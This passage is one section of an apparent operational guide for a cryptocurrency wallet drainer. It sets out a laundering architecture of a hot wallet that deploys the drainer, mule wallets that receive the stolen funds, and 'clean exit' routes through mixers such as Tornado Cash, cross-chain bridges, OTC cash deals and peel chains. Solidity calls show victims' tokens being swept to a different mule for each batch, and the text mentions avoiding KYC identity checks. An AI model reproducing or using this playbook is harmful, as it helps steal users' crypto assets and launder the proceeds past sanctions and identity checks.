## 11. Fund Flow Architecture

```
Level 1: Hot Wallet (deployer/caller)
  → deploys drainer, calls drainBatch
  → needs gas, nonce visible on explorer
  → `to` parameter in drain = Level 2

Level 2: Mule Wallets (collectors)
  → receive drained funds via `to` param
  → can be different address per batch call
  → no gas needed to receive

Level 3: Clean Exit
  → Tornado Cash / mixer (sanctioned but used)
  → Cross-chain bridge → different chain
  → CEX deposit (KYC = identity risk)
  → OTC P2P (cash, no record)
  → Peel chain (50+ small hops)
```

**Drainer `to` parameter is freely settable per call:**
```solidity
drainer.sweep(tokens, victims, mule1);   // batch 1 → mule 1
drainer.sweep(tokens, victims, mule2);   // batch 2 → mule 2
```

---

